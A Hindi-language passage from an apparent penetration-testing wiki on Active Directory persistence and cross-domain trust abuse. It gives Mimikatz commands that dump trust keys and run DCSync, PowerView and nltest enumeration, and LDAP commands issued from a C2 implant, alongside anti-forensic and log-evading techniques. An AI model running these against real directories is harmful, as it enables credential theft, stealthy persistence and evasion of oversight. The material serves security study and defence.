### <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder समूह

Active Directory में **AdminSDHolder** ऑब्जेक्ट **विशेषाधिकार प्राप्त समूहों** (जैसे Domain Admins और Enterprise Admins) की सुरक्षा सुनिश्चित करता है। यह अनधिकृत बदलावों को रोकने के लिए इन समूहों पर एक मानक **एक्सेस कंट्रोल लिस्ट (ACL)** लागू करता है। हालाँकि, इस सुविधा का दुरुपयोग किया जा सकता है; यदि कोई हमलावर AdminSDHolder की ACL में बदलाव करके किसी सामान्य उपयोगकर्ता को पूर्ण पहुँच दे दे, तो उस उपयोगकर्ता को सभी विशेषाधिकार प्राप्त समूहों पर व्यापक नियंत्रण मिल जाता है। इस प्रकार, सुरक्षा के लिए बनाया गया यह उपाय उल्टा असर डाल सकता है और बिना उचित निगरानी के अनुचित पहुँच की अनुमति दे सकता है।

[**AdminDSHolder समूह के बारे में अधिक जानकारी यहाँ।**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM क्रेडेंशियल

हर **डोमेन कंट्रोलर (DC)** में एक **स्थानीय प्रशासक** खाता होता है। ऐसी मशीन पर एडमिन अधिकार प्राप्त करके, **mimikatz** का उपयोग करके स्थानीय Administrator हैश निकाला जा सकता है। इसके बाद, इस पासवर्ड का उपयोग **सक्षम करने** के लिए रजिस्ट्री में बदलाव करना आवश्यक है, जिससे स्थानीय Administrator खाते तक दूरस्थ पहुँच मिल सके।


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>ACL के माध्यम से बने रहना

आप किसी **उपयोगकर्ता** को कुछ विशिष्ट डोमेन ऑब्जेक्ट पर **विशेष अनुमतियाँ** **दे** सकते हैं, जिससे वह उपयोगकर्ता **भविष्य में विशेषाधिकार बढ़ा सके**।


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>सुरक्षा डिस्क्रिप्टर

**सुरक्षा डिस्क्रिप्टर** का उपयोग यह **संग्रहित** करने के लिए किया जाता है कि किसी **ऑब्जेक्ट** के पास किसी **ऑब्जेक्ट** **पर** कौन-सी **अनुमतियाँ** हैं। यदि आप किसी ऑब्जेक्ट के **सुरक्षा डिस्क्रिप्टर** में बस **थोड़ा-सा बदलाव** **कर** सकते हैं, तो किसी विशेषाधिकार प्राप्त समूह का सदस्य बने बिना उस ऑब्जेक्ट पर बहुत उपयोगी विशेषाधिकार प्राप्त कर सकते हैं।


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>डायनेमिक ऑब्जेक्ट: फॉरेंसिक-विरोधी उपाय / बचाव

अल्पकालिक प्रिंसिपल/GPO/DNS रिकॉर्ड बनाने के लिए `dynamicObject` सहायक क्लास का दुरुपयोग करें, जिनमें `entryTTL`/`msDS-Entry-Time-To-Die` का उपयोग हो; ये टॉम्बस्टोन बनाए बिना अपने-आप मिट जाते हैं, जिससे LDAP साक्ष्य मिट जाता है, जबकि अनाथ SID बने रहते हैं, टूटे हुए `gPLink` संदर्भ या कैश किए गए DNS प्रतिसाद (उदाहरण के लिए, AdminSDHolder ACE प्रदूषण या दुर्भावनापूर्ण `gPCFileSysPath`/AD-एकीकृत DNS रीडायरेक्ट)।

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>स्केलेटन की

सभी डोमेन खातों तक पहुँच देने वाला **सार्वभौमिक पासवर्ड** बनाने के लिए, मेमोरी में **LSASS** को संशोधित करें।


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>कस्टम SSP

[SSP (सिक्योरिटी सपोर्ट प्रोवाइडर) क्या है, यह यहाँ जानें।](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
मशीन तक पहुँचने के लिए इस्तेमाल किए गए **क्रेडेंशियल** को **सादे पाठ** में **कैप्चर** करने के लिए आप अपना **खुद का SSP** बना सकते हैं।


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

यह AD में एक **नया डोमेन कंट्रोलर** पंजीकृत करता है और निर्दिष्ट ऑब्जेक्ट पर **एट्रिब्यूट पुश** करने के लिए इसका उपयोग करता है (SIDHistory, SPNs...) **बिना** **संशोधनों** के बारे में कोई **लॉग** छोड़े। आपको **रूट डोमेन** के भीतर होना चाहिए और आपके पास **DA विशेषाधिकार** होने चाहिए।\
ध्यान दें कि गलत डेटा इस्तेमाल करने पर काफी भद्दे लॉग दिखाई देंगे।


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>LAPS दृढ़ता

हमने पहले चर्चा की थी कि यदि आपके पास **LAPS पासवर्ड पढ़ने की पर्याप्त अनुमति** है, तो विशेषाधिकार कैसे बढ़ाए जाएँ। हालाँकि, इन पासवर्डों का उपयोग **पहुंच बनाए रखने** के लिए भी किया जा सकता है।\
देखें:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>फ़ॉरेस्ट में विशेषाधिकार वृद्धि - डोमेन ट्रस्ट

Microsoft **फ़ॉरेस्ट** को सुरक्षा सीमा मानता है। इसका अर्थ है कि **एक डोमेन से समझौता होने पर संभावित रूप से पूरा फ़ॉरेस्ट भी समझौता-ग्रस्त हो सकता है**।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

एक [**डोमेन ट्रस्ट**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) एक सुरक्षा तंत्र है, जो एक **डोमेन** के उपयोगकर्ता को दूसरे **डोमेन** के संसाधनों तक पहुँचने की अनुमति देता है। यह मूलतः दोनों डोमेनों के प्रमाणीकरण प्रणालियों के बीच एक कड़ी बनाता है, जिससे प्रमाणीकरण सत्यापन निर्बाध रूप से हो पाते हैं। जब डोमेन ट्रस्ट स्थापित करते हैं, तो वे अपने **डोमेन कंट्रोलरों (DCs)** में विशिष्ट **कुंजियों** का आदान-प्रदान करते हैं और उन्हें बनाए रखते हैं, जो ट्रस्ट की अखंडता के लिए अत्यंत महत्वपूर्ण हैं।

सामान्य स्थिति में, यदि कोई उपयोगकर्ता किसी **विश्वसनीय डोमेन** में किसी सेवा तक पहुँचना चाहता है, तो उसे पहले अपने डोमेन के DC से **इंटर-रीयल्म TGT** नामक एक विशेष टिकट का अनुरोध करना होता है। यह TGT एक साझा **कुंजी** से एन्क्रिप्ट किया जाता है, जिस पर दोनों डोमेन सहमत हुए होते हैं। इसके बाद उपयोगकर्ता सेवा टिकट (**TGS**) प्राप्त करने के लिए यह TGT **विश्वसनीय डोमेन के DC** को प्रस्तुत करता है। विश्वसनीय डोमेन के DC द्वारा इंटर-रीयल्म TGT का सफलतापूर्वक सत्यापन करने पर, वह TGS जारी करता है, जिससे उपयोगकर्ता को सेवा तक पहुँच मिलती है।

**चरण**:

1. **डोमेन 1** का एक **क्लाइंट कंप्यूटर** अपने **NTLM हैश** का उपयोग करके अपने **डोमेन कंट्रोलर (DC1)** से **टिकट ग्रांटिंग टिकट (TGT)** का अनुरोध करके प्रक्रिया शुरू करता है।
2. यदि क्लाइंट का सफलतापूर्वक प्रमाणीकरण हो जाता है, तो DC1 एक नया TGT जारी करता है।
3. इसके बाद क्लाइंट DC1 से **इंटर-रीयल्म TGT** का अनुरोध करता है, जिसकी **डोमेन 2** में संसाधनों तक पहुँचने के लिए आवश्यकता होती है।
4. इंटर-रीयल्म TGT को **ट्रस्ट कुंजी** से एन्क्रिप्ट किया जाता है, जिसे दो-तरफ़ा डोमेन ट्रस्ट के हिस्से के रूप में DC1 और DC2 साझा करते हैं।
5. क्लाइंट इंटर-रीयल्म TGT को **डोमेन 2 के डोमेन कंट्रोलर (DC2)** के पास ले जाता है।
6. DC2 अपनी साझा ट्रस्ट कुंजी का उपयोग करके इंटर-रीयल्म TGT की पुष्टि करता है और, यदि यह मान्य हो, तो क्लाइंट जिस सर्वर तक पहुँचना चाहता है, उसके लिए डोमेन 2 में **टिकट ग्रांटिंग सर्विस (TGS)** जारी करता है।
7. अंत में, क्लाइंट इस TGS को सर्वर के सामने प्रस्तुत करता है। सर्वर के खाते के हैश से एन्क्रिप्ट किया गया यह TGS, डोमेन 2 की सेवा तक पहुँच दिलाता है।

### <span class="translation-source-anchor" id="different-trusts"></span>अलग-अलग ट्रस्ट

यह ध्यान रखना महत्वपूर्ण है कि **ट्रस्ट एक-तरफ़ा या दो-तरफ़ा हो सकता है**। दो-तरफ़ा विकल्प में, दोनों डोमेन एक-दूसरे पर भरोसा करते हैं, लेकिन **एक-तरफ़ा** ट्रस्ट संबंध में एक डोमेन **विश्वसनीय** और दूसरा **भरोसा करने वाला** डोमेन होता है। आखिरी स्थिति में, **आप विश्वसनीय डोमेन से केवल भरोसा करने वाले डोमेन के संसाधनों तक पहुँच पाएँगे**।

यदि डोमेन A, डोमेन B पर भरोसा करता है, तो A भरोसा करने वाला डोमेन है और B विश्वसनीय डोमेन है। इसके अलावा, **डोमेन A** में यह **आउटबाउंड ट्रस्ट** होगा, जबकि **डोमेन B** में यह **इनबाउंड ट्रस्ट** होगा।

**अलग-अलग ट्रस्ट संबंध**

- **पैरेंट-चाइल्ड ट्रस्ट**: एक ही फ़ॉरेस्ट में यह आम व्यवस्था है, जिसमें चाइल्ड डोमेन का अपने पैरेंट डोमेन के साथ अपने-आप दो-तरफ़ा ट्रांज़िटिव ट्रस्ट बन जाता है। मूलतः, इसका अर्थ है कि प्रमाणीकरण अनुरोध पैरेंट और चाइल्ड के बीच निर्बाध रूप से आ-जा सकते हैं।
- **क्रॉस-लिंक ट्रस्ट**: इन्हें "शॉर्टकट ट्रस्ट" भी कहा जाता है। रेफ़रल प्रक्रिया तेज़ करने के लिए इन्हें चाइल्ड डोमेन के बीच स्थापित किया जाता है। जटिल फ़ॉरेस्ट में, प्रमाणीकरण रेफ़रल को आमतौर पर फ़ॉरेस्ट रूट तक ऊपर और फिर लक्ष्य डोमेन तक नीचे जाना पड़ता है। क्रॉस-लिंक बनाने से यह रास्ता छोटा हो जाता है, जो भौगोलिक रूप से दूर-दूर तक फैले परिवेशों में विशेष रूप से लाभदायक है।
- **एक्सटर्नल ट्रस्ट**: ये अलग-अलग, असंबंधित डोमेन के बीच स्थापित किए जाते हैं और स्वभाव से नॉन-ट्रांज़िटिव होते हैं। [Microsoft के दस्तावेज़](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>) के अनुसार, एक्सटर्नल ट्रस्ट उन डोमेन के संसाधनों तक पहुँचने के लिए उपयोगी हैं जो मौजूदा फ़ॉरेस्ट के बाहर हैं और फ़ॉरेस्ट ट्रस्ट से जुड़े नहीं हैं। एक्सटर्नल ट्रस्ट के साथ SID फ़िल्टरिंग से सुरक्षा मज़बूत होती है।
- **ट्री-रूट ट्रस्ट**: ये फ़ॉरेस्ट रूट डोमेन और नए जोड़े गए ट्री रूट के बीच अपने-आप स्थापित हो जाते हैं। हालाँकि इनका सामना आम तौर पर नहीं होता, ट्री-रूट ट्रस्ट फ़ॉरेस्ट में नए डोमेन ट्री जोड़ने के लिए महत्वपूर्ण हैं। इनसे वे अपना अनूठा डोमेन नाम बनाए रख पाते हैं और दो-तरफ़ा ट्रांज़िटिविटी सुनिश्चित होती है। अधिक जानकारी [Microsoft की मार्गदर्शिका](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>) में मिल सकती है।
- **फ़ॉरेस्ट ट्रस्ट**: यह दो फ़ॉरेस्ट रूट डोमेन के बीच दो-तरफ़ा ट्रांज़िटिव ट्रस्ट होता है और सुरक्षा बढ़ाने के लिए SID फ़िल्टरिंग भी लागू करता है।
- **MIT ट्रस्ट**: ये गैर-Windows, [RFC4120-अनुरूप](https://tools.ietf.org/html/rfc4120) Kerberos डोमेन के साथ स्थापित किए जाते हैं। MIT ट्रस्ट कुछ विशेष प्रकार के परिवेशों के लिए हैं, जहाँ Windows इकोसिस्टम के बाहर Kerberos-आधारित सिस्टम के साथ एकीकरण की आवश्यकता होती है।

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>**ट्रस्ट संबंधों** में अन्य अंतर

- विश्वास संबंध **ट्रांज़िटिव** भी हो सकता है (A, B पर भरोसा करता है; B, C पर भरोसा करता है, तो A, C पर भरोसा करता है) या **नॉन-ट्रांज़िटिव**।
- विश्वास संबंध को **द्विदिशीय विश्वास** (दोनों एक-दूसरे पर भरोसा करते हैं) या **एकतरफ़ा विश्वास** (उनमें से केवल एक दूसरे पर भरोसा करता है) के रूप में स्थापित किया जा सकता है।

### <span class="translation-source-anchor" id="attack-path"></span>अटैक पाथ

1. विश्वास संबंधों की **गणना करें**
2. जाँचें कि क्या किसी **सुरक्षा प्रिंसिपल** (उपयोगकर्ता/समूह/कंप्यूटर) को **अन्य डोमेन** के संसाधनों तक **पहुँच** है—संभवतः ACE प्रविष्टियों के ज़रिए या अन्य डोमेन के समूहों का सदस्य होने के कारण। **डोमेनों के बीच संबंधों** को देखें (संभवतः इसी उद्देश्य से विश्वास संबंध बनाया गया था)।
   1. इस मामले में kerberoast एक और विकल्प हो सकता है।
3. **भेदें** उन **खातों** को जो डोमेनों में **पिवट** कर सकते हैं।

दूसरे डोमेन के संसाधनों तक पहुँच रखने वाले हमलावर मुख्य रूप से तीन तरीकों से ऐसा कर सकते हैं:

- **स्थानीय समूह सदस्यता**: प्रिंसिपल को मशीनों के स्थानीय समूहों में जोड़ा जा सकता है, जैसे किसी सर्वर पर “Administrators” समूह में, जिससे उन्हें उस मशीन पर काफ़ी नियंत्रण मिल जाता है।
- **विदेशी डोमेन समूह सदस्यता**: प्रिंसिपल विदेशी डोमेन के समूहों के सदस्य भी हो सकते हैं। हालाँकि, इस तरीके की प्रभावशीलता विश्वास संबंध के प्रकार और समूह के दायरे पर निर्भर करती है।
- **एक्सेस कंट्रोल लिस्ट (ACLs)**: प्रिंसिपल को किसी **ACL** में निर्दिष्ट किया जा सकता है, विशेषकर **DACL** के भीतर **ACEs** में इकाइयों के रूप में, जिससे उन्हें विशिष्ट संसाधनों तक पहुँच मिलती है। ACLs, DACLs और ACEs की कार्यप्रणाली को गहराई से समझने के इच्छुक लोगों के लिए, “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” शीर्षक वाला श्वेतपत्र एक अत्यंत उपयोगी संसाधन है।<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>अनुमतियों वाले बाहरी उपयोगकर्ता/समूह खोजें

डोमेन में विदेशी सुरक्षा प्रिंसिपल खोजने के लिए आप **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** देख सकते हैं। ये **किसी बाहरी डोमेन/फ़ॉरेस्ट** के उपयोगकर्ता/समूह होंगे।

आप इसे **Bloodhound** में या powerview का उपयोग करके जाँच सकते हैं:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>चाइल्ड से पैरेंट फ़ॉरेस्ट में विशेषाधिकार बढ़ाना

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

डोमेन ट्रस्ट की गणना करने के अन्य तरीके:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> दो **विश्वसनीय कुंजियाँ** हैं: एक _Child --> Parent_ के लिए और दूसरी _Parent_ --> _Child_ के लिए।\
> वर्तमान डोमेन द्वारा इस्तेमाल की जाने वाली कुंजी प्राप्त करने के लिए आप यह कमांड चला सकते हैं:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>SID-History इंजेक्शन

SID-History इंजेक्शन के ज़रिए ट्रस्ट का दुरुपयोग करके एंटरप्राइज़ एडमिन के रूप में चाइल्ड/पैरेंट डोमेन तक विशेषाधिकार बढ़ाएँ:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>लिखने योग्य Configuration NC का शोषण

यह समझना महत्वपूर्ण है कि Configuration Naming Context (NC) का शोषण कैसे किया जा सकता है। Configuration NC, Active Directory (AD) परिवेश में पूरे फ़ॉरेस्ट के कॉन्फ़िगरेशन डेटा के लिए एक केंद्रीय भंडार का काम करता है। यह डेटा फ़ॉरेस्ट के प्रत्येक डोमेन कंट्रोलर (DC) में प्रतिकृत किया जाता है, और लेखन-योग्य DC, Configuration NC की लेखन-योग्य प्रति बनाए रखते हैं। इसका फ़ायदा उठाने के लिए, आपके पास **किसी DC पर SYSTEM विशेषाधिकार** होने चाहिए, और बेहतर होगा कि वह चाइल्ड DC हो।

**GPO को रूट DC साइट से लिंक करें**

Configuration NC के Sites कंटेनर में AD फ़ॉरेस्ट के भीतर डोमेन से जुड़े सभी कंप्यूटरों की साइटों की जानकारी होती है। किसी भी DC पर SYSTEM विशेषाधिकारों के साथ काम करके, हमलावर GPO को रूट DC साइटों से लिंक कर सकते हैं। इस कार्रवाई से इन साइटों पर लागू नीतियों में हेरफेर करके संभावित रूप से रूट डोमेन से छेड़छाड़ की जा सकती है।

गहन जानकारी के लिए, [SID फ़िल्टरिंग को बायपास करना](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4) पर शोध देखा जा सकता है।<sup>[[12]](#references)</sup> चाइल्ड DC से साइट-लिंकिंग की व्यावहारिक प्रक्रिया के लिए, [क्रॉस-डोमेन साइट GPO लिंकिंग](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc) देखें।

**फ़ॉरेस्ट के किसी भी gMSA से छेड़छाड़ करें**

हमले का एक तरीका डोमेन के विशेषाधिकार-प्राप्त gMSA को निशाना बनाना है। gMSA के पासवर्ड की गणना के लिए ज़रूरी KDS Root कुंजी, Configuration NC में संग्रहीत होती है। किसी भी DC पर SYSTEM विशेषाधिकारों के साथ, KDS Root कुंजी तक पहुँचना और पूरे फ़ॉरेस्ट के किसी भी gMSA के पासवर्ड की गणना करना संभव है।

विस्तृत विश्लेषण और चरण-दर-चरण मार्गदर्शन यहाँ मिल सकता है:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

पूरक डेलीगेटेड MSA हमला (BadSuccessor – माइग्रेशन एट्रिब्यूट का दुरुपयोग):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

अतिरिक्त बाहरी शोध: [Golden gMSA Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)।<sup>[[13]](#references)</sup>

**स्कीमा परिवर्तन हमला**

इस तरीके में धैर्य की आवश्यकता होती है—नए विशेषाधिकार-प्राप्त AD ऑब्जेक्ट बनने की प्रतीक्षा करनी पड़ती है। SYSTEM विशेषाधिकारों के साथ, हमलावर किसी भी उपयोगकर्ता को सभी क्लास पर पूर्ण नियंत्रण देने के लिए AD Schema में बदलाव कर सकता है। इससे नए बनाए गए AD ऑब्जेक्ट तक अनधिकृत पहुँच और उन पर नियंत्रण मिल सकता है।

आगे पढ़ें: [Schema Change Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)।<sup>[[14]](#references)</sup>

**ADCS ESC5 के ज़रिए DA से EA तक**

ADCS ESC5 भेद्यता, Public Key Infrastructure (PKI) ऑब्जेक्ट पर नियंत्रण को निशाना बनाती है, ताकि ऐसा सर्टिफ़िकेट टेम्पलेट बनाया जा सके जो फ़ॉरेस्ट के किसी भी उपयोगकर्ता के रूप में प्रमाणीकरण की अनुमति देता है। चूँकि PKI ऑब्जेक्ट Configuration NC में रहते हैं, इसलिए लेखन-योग्य चाइल्ड DC से छेड़छाड़ करने पर ESC5 हमले किए जा सकते हैं।

इस बारे में अधिक जानकारी [ESC5 के ज़रिए DA से EA तक](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/) में पढ़ी जा सकती है।<sup>[[15]](#references)</sup> जिन परिस्थितियों में ADCS मौजूद नहीं है, वहाँ हमलावर आवश्यक घटक स्थापित कर सकता है, जैसा कि [चाइल्ड डोमेन एडमिन से एंटरप्राइज़ एडमिन तक विशेषाधिकार बढ़ाना](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/) में बताया गया है।<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>बाहरी फ़ॉरेस्ट डोमेन - एकतरफ़ा (इनबाउंड) या द्विदिश

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

इस परिदृश्य में, किसी बाहरी डोमेन द्वारा **आपके डोमेन पर भरोसा किया जाता है** , जिससे आपको उस पर **अनिर्धारित अनुमतियाँ** मिलती हैं। आपको यह पता लगाना होगा कि **आपके डोमेन के किन प्रिंसिपल्स को बाहरी डोमेन पर किस तरह की पहुँच** प्राप्त है, और फिर उसका फ़ायदा उठाने की कोशिश करनी होगी:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>बाहरी फ़ॉरेस्ट डोमेन - एकतरफ़ा (आउटबाउंड)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

इस परिदृश्य में **आपका डोमेन** किसी **अलग डोमेन** के प्रिंसिपल को कुछ **विशेषाधिकार** देने के लिए **भरोसा कर रहा है**।

हालाँकि, जब भरोसा करने वाला डोमेन किसी **डोमेन पर भरोसा करता है** , तो विश्वसनीय डोमेन एक **उपयोगकर्ता बनाता है** जिसका **नाम पहले से अनुमानित किया जा सकता है** और जिसका **पासवर्ड, विश्वसनीय डोमेन का पासवर्ड होता है**। इसका मतलब है कि **विश्वास करने वाले डोमेन के किसी उपयोगकर्ता तक पहुँचकर विश्वसनीय डोमेन में प्रवेश करना** , उसकी गणना करना और फिर अधिक विशेषाधिकार प्राप्त करने की कोशिश करना संभव है:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

विश्वसनीय डोमेन से छेड़छाड़ करने का एक अन्य तरीका, डोमेन ट्रस्ट की **विपरीत दिशा** में बनाया गया [**SQL विश्वसनीय लिंक**](abusing-ad-mssql.md#mssql-trusted-links) ढूँढ़ना है (जो बहुत आम नहीं है)।

विश्वसनीय डोमेन से छेड़छाड़ करने का एक और तरीका यह है कि ऐसी मशीन पर प्रतीक्षा करें जहाँ **विश्वसनीय डोमेन का कोई उपयोगकर्ता लॉग इन करने के लिए पहुँच सकता हो**—**RDP** के ज़रिए। इसके बाद, हमलावर RDP सत्र प्रक्रिया में कोड इंजेक्ट कर सकता है और वहाँ से **पीड़ित के मूल डोमेन तक पहुँच सकता है**।\
इसके अलावा, यदि **पीड़ित ने अपनी हार्ड ड्राइव माउंट की हुई हो**, तो हमलावर **RDP सत्र** प्रक्रिया से हार्ड ड्राइव के **स्टार्टअप फ़ोल्डर** में **बैकडोर** रख सकता है। इस तकनीक को **RDPInception** कहते हैं।


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>डोमेन ट्रस्ट के दुरुपयोग को कम करना

### <span class="translation-source-anchor" id="sid-filtering"></span>**SID फ़िल्टरिंग:**

- फ़ॉरेस्ट ट्रस्ट के पार SID इतिहास विशेषता का फ़ायदा उठाने वाले हमलों का जोखिम SID फ़िल्टरिंग से कम होता है, जो डिफ़ॉल्ट रूप से सभी इंटर-फ़ॉरेस्ट ट्रस्ट पर सक्रिय रहती है। यह इस धारणा पर आधारित है कि इंट्रा-फ़ॉरेस्ट ट्रस्ट सुरक्षित हैं; Microsoft के रुख के अनुसार, सुरक्षा सीमा डोमेन के बजाय फ़ॉरेस्ट है।
- हालाँकि, इसमें एक पेच है: SID फ़िल्टरिंग अनुप्रयोगों और उपयोगकर्ता की पहुँच में बाधा डाल सकती है, इसलिए इसे कभी-कभी निष्क्रिय कर दिया जाता है।

### <span class="translation-source-anchor" id="selective-authentication"></span>**चयनात्मक प्रमाणीकरण:**

- इंटर-फ़ॉरेस्ट ट्रस्ट के लिए चयनात्मक प्रमाणीकरण का उपयोग यह सुनिश्चित करता है कि दोनों फ़ॉरेस्ट के उपयोगकर्ता अपने-आप प्रमाणित न हों। इसके बजाय, उपयोगकर्ताओं को ट्रस्ट देने वाले डोमेन या फ़ॉरेस्ट के डोमेन और सर्वर तक पहुँचने के लिए स्पष्ट अनुमतियाँ आवश्यक होती हैं।
- ध्यान दें कि ये उपाय लिखने योग्य Configuration Naming Context (NC) के शोषण या ट्रस्ट खाते पर होने वाले हमलों से सुरक्षा नहीं देते।

[**ired.team पर डोमेन ट्रस्ट के बारे में अधिक जानकारी।**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>होस्ट पर मौजूद इम्प्लांट से LDAP-आधारित AD का दुरुपयोग

[LDAP BOF Collection](https://github.com/P0142/LDAP-Bof-Collection), bloodyAD-शैली के LDAP प्रिमिटिव को x64 Beacon Object Files के रूप में फिर से लागू करता है, जो पूरी तरह होस्ट पर मौजूद इम्प्लांट (जैसे, Adaptix C2) के भीतर चलते हैं। ऑपरेटर `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make` के साथ पैक को कंपाइल करते हैं, `ldap.axs` लोड करते हैं, और फिर बीकन से `ldap <subcommand>` कॉल करते हैं। सारा ट्रैफ़िक LDAP (389) पर मौजूदा लॉगऑन सुरक्षा संदर्भ के तहत साइनिंग/सीलिंग के साथ, या ऑटो-सर्टिफ़िकेट ट्रस्ट वाले LDAPS (636) पर चलता है; इसलिए सॉक्स प्रॉक्सी या डिस्क आर्टिफ़ैक्ट की ज़रूरत नहीं होती।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>इम्प्लांट की ओर से LDAP गणना

- `get-users`, `get-computers`, `get-groups`, `get-usergroups`, और `get-groupmembers` छोटे नामों/OU पथों को पूर्ण DN में बदलते हैं और उनसे संबंधित ऑब्जेक्ट डंप करते हैं।
- `get-object`, `get-attribute`, और `get-domaininfo` मनमानी विशेषताएँ (सुरक्षा डिस्क्रिप्टर सहित) तथा `rootDSE` से फ़ॉरेस्ट/डोमेन का मेटाडेटा प्राप्त करते हैं।
- `get-uac`, `get-spn`, `get-delegation`, और `get-rbcd` LDAP से ही पासवर्ड-क्रैकिंग के संभावित लक्ष्य, डेलिगेशन सेटिंग और मौजूदा [संसाधन-आधारित सीमित डेलिगेशन](resource-based-constrained-delegation.md) डिस्क्रिप्टर दिखाते हैं।
- `get-acl` और `get-writable --detailed` DACL को पार्स करके ट्रस्टी, अधिकार (GenericAll/WriteDACL/WriteOwner/विशेषता लिखने के अधिकार) और इनहेरिटेंस की सूची देते हैं, जिससे ACL विशेषाधिकार-वृद्धि के लिए तुरंत लक्ष्य मिल जाते हैं।

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>विशेषाधिकार-वृद्धि और स्थायित्व के लिए LDAP लेखन प्रिमिटिव

- ऑब्जेक्ट बनाने वाले BOF (`add-user`, `add-computer`, `add-group`, `add-ou`) ऑपरेटर को उन जगहों पर नए प्रिंसिपल या मशीन खाते तैयार करने देते हैं जहाँ OU के अधिकार उपलब्ध हों। लेखन-गुणधर्म के अधिकार मिल जाने पर `add-groupmember`, `set-password`, `add-attribute`, और `set-attribute` सीधे लक्ष्यों पर नियंत्रण कर लेते हैं।
